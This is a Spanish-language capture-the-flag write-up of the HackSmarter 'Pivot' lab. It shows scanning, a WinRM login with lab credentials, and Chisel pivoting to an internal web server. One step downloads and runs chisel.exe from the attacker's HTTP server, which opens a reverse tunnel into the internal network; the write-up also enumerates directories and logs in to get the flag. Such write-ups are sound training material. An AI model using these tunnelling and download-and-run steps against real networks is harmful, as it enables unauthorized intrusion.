# Writeup: Pivot (HackSmarter)

Pivot es una máquina que modela un escenario de **pivoting** en el que el atacante no tiene acceso directo al servidor web objetivo. La cadena de compromiso comienza con el acceso a un **Windows Server** (`ws.lab`) mediante WinRM con credenciales válidas, que se utiliza como **punto de pivote** para alcanzar el servidor web en una red interna no enrutable desde la máquina atacante. Desde el Windows Server se confirma la conectividad al servidor web, se despliega **Chisel** para crear un **túnel reverso** que redirige el puerto 80 del web server al puerto 80 local del atacante, y se enumera la aplicación web a través del túnel. Finalmente, se localiza un panel de login (`login.html` + `auth.php`) y se autentica con las credenciales proporcionadas (`t.ramsbey`) para obtener la flag.

---

## Objetivo

Eres un penetration tester del Hack Smarter Red Team. Durante el engagement, has descubierto credenciales para un servidor web, pero tu máquina de ataque **no tiene acceso directo al puerto 80** del servidor web. Tu objetivo:

- Conectarte al Windows Server.
- Usar el Windows Server como punto de pivote para acceder al servidor web.
- Descubrir el login del servidor web.
- Iniciar sesión para demostrar el impacto (y obtener la flag).

**Credenciales del Windows Server:**

```
j.smith
HackSmarter123
```

**Credenciales del servidor web:**

```
t.ramsbey
HackSmarter123321123
```

---

## Fase 1: Reconocimiento

### 1.1 Escaneo del servidor web

```bash
sudo nmap -sS --min-rate 500 -p- -Pn -n -vv 10.1.84.98 -oG allPorts_web
```

**Resultado (extracto):**

```
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-08 14:43 -0500
Initiating SYN Stealth Scan at 14:43
Scanning 10.1.84.98 [65535 ports]
Discovered open port 22/tcp on 10.1.84.98
```

**Hallazgo:** el servidor web (`10.1.84.98`) solo tiene el puerto **22 (SSH)** abierto. El puerto **80 no es accesible** desde nuestra máquina, lo que confirma el escenario planteado en el enunciado: necesitamos un pivote para alcanzarlo.

### 1.2 Escaneo del Windows Server

```bash
sudo nmap -sS --min-rate 500 -p- -Pn -n -vv 10.1.167.116 -oG allPorts_windows
```

**Resultado (extracto):**

```
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-08 14:46 -0500
Initiating SYN Stealth Scan at 14:46
Scanning 10.1.167.116 [65535 ports]
Discovered open port 445/tcp on 10.1.167.116
Discovered open port 135/tcp on 10.1.167.116
Discovered open port 139/tcp on 10.1.167.116
Discovered open port 3389/tcp on 10.1.167.116
Discovered open port 49669/tcp on 10.1.167.116
Discovered open port 49665/tcp on 10.1.167.116
Discovered open port 47001/tcp on 10.1.167.116
Discovered open port 49668/tcp on 10.1.167.116
Discovered open port 49664/tcp on 10.1.167.116
Discovered open port 49666/tcp on 10.1.167.116
Discovered open port 5357/tcp on 10.1.167.116
Discovered open port 5985/tcp on 10.1.167.116
```

**Observaciones clave:**

- **WinRM (5985)** abierto → shell remota con credenciales válidas.
- **SMB (445)**, **RDP (3389)** y **RPC (135)** abiertos.
- **5357** (WSD) y varios puertos RPC dinámicos.

**Hallazgo:** el Windows Server (`10.1.167.116`) es accesible desde nuestra máquina. Es el punto de entrada y el pivote hacia el servidor web.

---

## Fase 2: Acceso inicial al Windows Server

Con las credenciales de `j.smith`, accedemos por WinRM:

```bash
evil-winrm -u 'j.smith' -p 'HackSmarter123' -i ws.lab
```

**Resultado (extracto):**

```
Evil-WinRM shell v4.1
Info: Establishing connection to remote endpoint
Info: Connection successful
*Evil-WinRM* PS C:\Users\j.smith\Documents>
```

**Hallazgo:** shell como `j.smith` en `ws.lab`.

### 2.1 Confirmación de la topología

Verificamos que el Windows Server tiene conectividad con el servidor web:

```powershell
*Evil-WinRM* PS C:\Users\j.smith\Documents> ping 10.1.84.98
```

**Resultado:**

```
Pinging 10.1.84.98 with 32 bytes of data:
Reply from 10.1.84.98: bytes=32 time=1ms TTL=64
Reply from 10.1.84.98: bytes=32 time<1ms TTL=64
Reply from 10.1.84.98: bytes=32 time=1ms TTL=64
Reply from 10.1.84.98: bytes=32 time<1ms TTL=64

Ping statistics for 10.1.84.98:
    Packets: Sent = 4, Received = 4, Lost = 0 (0% loss),
Approximate round trip times in milli-seconds:
    Minimum = 0ms, Maximum = 1ms, Average = 0ms
```

**Hallazgo:** el Windows Server **sí tiene conectividad** con el servidor web (`10.1.84.98`). Es un pivote viable.

### 2.2 Arquitectura del pivote

Antes de descargar Chisel, comprobamos la arquitectura del Windows Server para elegir el binario correcto:

```powershell
*Evil-WinRM* PS C:\Users\j.smith\Documents> $env:PROCESSOR_ARCHITECTURE
```

**Resultado:**

```
AMD64
```

**Hallazgo:** arquitectura **x86_64** (AMD64). Descargaremos el binario de Chisel para Windows amd64.

---

## Fase 3: Pivote con Chisel

### 3.1 ¿Qué es Chisel y cómo funciona el túnel reverso?

**Chisel** es una herramienta de tunneling escrita en Go que crea túneles TCP/UDP a través de HTTP/WebSocket. En este escenario usamos el modo **reverse**, en el que:

1. El **servidor Chisel** corre en la máquina atacante (Kali) y escucha en un puerto (por ejemplo, 8000).
2. El **cliente Chisel** corre en la máquina pivote (Windows Server) y se conecta al servidor Chisel.
3. El servidor Chisel crea un **listener local** (por ejemplo, `0.0.0.0:80`) que **redirige** el tráfico al destino especificado por el cliente (el servidor web `10.1.84.98:80`).

El flujo es:

```
Atacante (Kali)                    Windows Server (pivote)              Web Server
-----------------                  -----------------------              ----------
127.0.0.1:80  ──[Chisel]──▶  10.1.167.116  ──[TCP]──▶  10.1.84.98:80
```

Desde la perspectiva del atacante, `127.0.0.1:80` **es** el servidor web. El túnel se encarga de enrutar todo el tráfico a través del Windows Server.

### 3.2 Servidor Chisel en Kali

En Kali, iniciamos el servidor Chisel en modo reverse:

```bash
chisel server -p 8000 --reverse
```

**Resultado:**

```
2026/12/08 15:06:58 server: Reverse tunnelling enabled
2026/12/08 15:06:58 server: Fingerprint H9/7/qV3UASHcAEmsCllzX2409Dk3cQGpMBOORh79aM=
2026/12/08 15:06:58 server: Listening on http://0.0.0.0:8000
```

**Hallazgo:** el servidor Chisel está escuchando en `0.0.0.0:8000` y acepta conexiones reversas.

### 3.3 Cliente Chisel en el Windows Server

Descargamos Chisel en el Windows Server desde nuestro servidor HTTP local:

```powershell
*Evil-WinRM* PS C:\Users\j.smith\Documents> wget http://10.200.137.22:8000/chisel.exe -o c.exe
```

**Resultado:**

```
*Evil-WinRM* PS C:\Users\j.smith\Documents> ls

    Directory: C:\Users\j.smith\Documents

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         12/8/2026  10:29 AM       11954176 c.exe
```

Ejecutamos el cliente Chisel con una **redirección reversa** (`R:`) que mapea el puerto `80` local del servidor Chisel (Kali) al puerto `80` del servidor web (`10.1.84.98`):

```powershell
*Evil-WinRM* PS C:\Users\j.smith\Documents> .\c.exe client 10.200.137.22:8000 R:80:10.1.84.98:80
```

**Resultado:**

```
2026/12/08 20:07:56 client: Connecting to ws://10.200.137.22:8000
2026/12/08 20:07:57 client: Connected (Latency 101.9098ms)
```

**En el servidor Chisel (Kali):**

```
2026/12/08 15:07:53 server: session#1: Client version (1.12.0) differs from server version (1.13.0-0kali1)
2026/12/08 15:07:53 server: session#1: Open (user=- addr=10.1.167.116:49742 remotes=R:0.0.0.0:80:10.1.84.98:80)
2026/12/08 15:07:53 server: session#1: tun: proxy#R:80=>10.1.84.98:80: Listening
```

**Análisis de la sintaxis `R:80:10.1.84.98:80`:**

- **`R:`** → redirección reversa. El listener se crea en el **servidor** (Kali), no en el cliente.
- **`80`** → puerto local en Kali donde se escucha (el que usará el atacante).
- **`10.1.84.98:80`** → destino real (el servidor web y su puerto 80), al que solo el cliente (Windows Server) tiene acceso.

**Hallazgo:** el túnel está activo. Cualquier conexión a `127.0.0.1:80` en Kali se reenvía a `10.1.84.98:80` a través del Windows Server.

---

## Fase 4: Enumeración web a través del túnel

Verificamos que el túnel funciona:

```bash
curl -I http://127.0.0.1
```

**Resultado:**

```
HTTP/1.1 200 OK
Date: Tue, 08 Dec 2026 20:09:10 GMT
Server: Apache/2.4.52 (Ubuntu)
Last-Modified: Sun, 14 Sep 2025 01:36:36 GMT
ETag: "29af-63eb8eae8be11"
Accept-Ranges: bytes
Content-Length: 10671
Vary: Accept-Encoding
Content-Type: text/html
```

**Hallazgo:** el servidor web responde a través del túnel. Es un **Apache 2.4.52 sobre Ubuntu**.

Desde el navegador, `http://127.0.0.1` muestra la página por defecto de Apache. Enumeramos directorios y archivos con `feroxbuster`, incluyendo extensiones `.php` y `.html`:

```bash
feroxbuster -u http://127.0.0.1 -x .php,.html
```

**Resultado:**

```
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.13.1
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://127.0.0.1/
 🚩  In-Scope Url          │ 127.0.0.1
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.13.1
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 💲  Extensions            │ [php, html]
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
 🎉  New Version Available │ https://github.com/epi052/feroxbuster/releases/latest
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
404      GET        9l       31w      271c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        9l       28w      274c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET      363l      961w    10671c http://127.0.0.1/index.html
200      GET        0l        0w        0c http://127.0.0.1/auth.php
200      GET       22l      105w     5952c http://127.0.0.1/icons/ubuntu-logo.png
200      GET      363l      961w    10671c http://127.0.0.1/
200      GET        5l       31w      423c http://127.0.0.1/login.html
```

**Hallazgo:** se identifican dos archivos relevantes:

- **`login.html`** → panel de login.
- **`auth.php`** → script de autenticación que procesa el formulario.

Inspeccionamos `login.html`:

```bash
curl http://127.0.0.1/login.html
```

**Resultado:**

```html
<!DOCTYPE html> <html> <head> <title>Login</title> </head> <body> <h2>Hack Smarter Login</h2> <form action="auth.php" method="post"> <label for="username">Username:</label><br> <input 
        type="text" id="username" name="username"><br><br> <label for="password">Password:</label><br> <input type="password" id="password" name="password"><br><br> <input 
        type="submit" value="Login">
    </form> </body> </html>
```

**Hallazgo:** el formulario envía las credenciales por `POST` a `auth.php`, con los campos `username` y `password`. Es un formulario de login estándar.

---

## Fase 5: Autenticación y obtención de la flag

Con el panel de login localizado a través del túnel y las credenciales del servidor web proporcionadas en el enunciado (`t.ramsbey:HackSmarter123321123`), nos autenticamos desde el navegador en `http://127.0.0.1/login.html`.

El `auth.php` procesa la autenticación y, tras el login exitoso, devuelve la flag.

**Hallazgo:** flag obtenida. El objetivo del laboratorio está cumplido.

---

## 📌 Conclusión

1. **Reconocimiento** → el servidor web (`10.1.84.98`) solo expone SSH (22); el puerto 80 no es accesible desde la máquina atacante. El Windows Server (`10.1.167.116`) expone WinRM (5985), SMB (445), RDP (3389) y RPC.
2. **Acceso inicial** → WinRM como `j.smith` en `ws.lab`.
3. **Confirmación de topología** → `ping 10.1.84.98` desde el Windows Server confirma conectividad al servidor web.
4. **Pivote con Chisel** → servidor Chisel en Kali (`--reverse`), cliente Chisel en el Windows Server con `R:80:10.1.84.98:80`.
5. **Enumeración web a través del túnel** → `feroxbuster` sobre `http://127.0.0.1` descubre `login.html` y `auth.php`.
6. **Autenticación** → login con `t.ramsbey:HackSmarter123321123` → flag.

---
